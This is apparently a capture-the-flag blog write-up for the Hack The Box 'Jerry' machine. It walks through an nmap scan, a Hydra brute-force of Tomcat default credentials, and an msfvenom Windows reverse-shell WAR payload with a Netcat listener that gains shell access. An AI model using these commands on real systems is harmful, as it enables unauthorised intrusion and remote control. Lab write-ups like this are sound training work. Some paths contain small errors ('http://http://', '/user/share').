---
title: "Jerry"
description: "The route through Hack The Box Jerry: service discovery, Tomcat, and the steps taken in the lab."
section: lab
date: "2020-10-14T10:00:00+03:00"
permalink: "/en/posts/jerry/"
image:
  path: /assets/img/jerry/machine.webp
  alt: "The Jerry page on Hack The Box"
lab:
  platform: Hack The Box
  kind: machine
  topic: Windows
  tools: [nmap, hydra, msfvenom]
---

# Overview

![The Jerry page on Hack The Box](/assets/img/jerry/machine.webp)

### Host discovery

We will use Nmap for host discovery.

```shell
nmap -sV -sC 10.10.10.95
```

This machine has port 8080 open and runs “Apache Tomcat/Coyote JSP engine”, an HTTP web server environment for running Java applications.

![The nmap results for Jerry](/assets/img/jerry/nmap.webp)

![The Apache Tomcat 7 start page](/assets/img/jerry/tomcat.webp)

![Tomcat's 401 page](/assets/img/jerry/unauthorized.webp)

Open http://http://10.10.10.95:8080/manager/ and log in with the default credentials shown above.

## Brute-forcing Tomcat default credentials with Hydra and SecLists

A second approach is to brute-force the Tomcat login page. Open Burp Suite, copy the request, and then use it with Hydra to find the Tomcat username and password. First, install the wordlist containing Tomcat default credentials.

```terminal
sudo apt install seclists
hydra -C /user/share/seclists/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt http-get://10.10.10.95:8080/manager/html
```

![The hydra output](/assets/img/jerry/hydra.webp)

Log in at http://10.10.10.95:8080/manager with the credentials found above.

![The Tomcat Manager sign-in window](/assets/img/jerry/login.webp)

We have successfully reached the Tomcat dashboard. It allows file uploads, so uploading a payload may be enough to gain access to the server.

![The Tomcat Manager form for WAR files](/assets/img/jerry/deploy.webp)

## Generating payloads

We will use msfvenom to create a payload, upload it, and then set up a Netcat listener.

```terminal
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.9 LPORT=1234 -f war > exploit.war
```

Unzip the generated file to find the JSP filename. We will need it in the URL when we run the payload. The target host will then connect back to our Netcat listener.

```terminal
unzip exploit.war
```

![The contents of the WAR file](/assets/img/jerry/jsp.webp)

```terminal
nc -nlvp 1234
```

Next, open http://10.10.10.95:8080/exploit/mroilmcirxmx.jsp.

We now have access to the host.

![The terminal with the flag files, values covered](/assets/img/jerry/flags.webp)

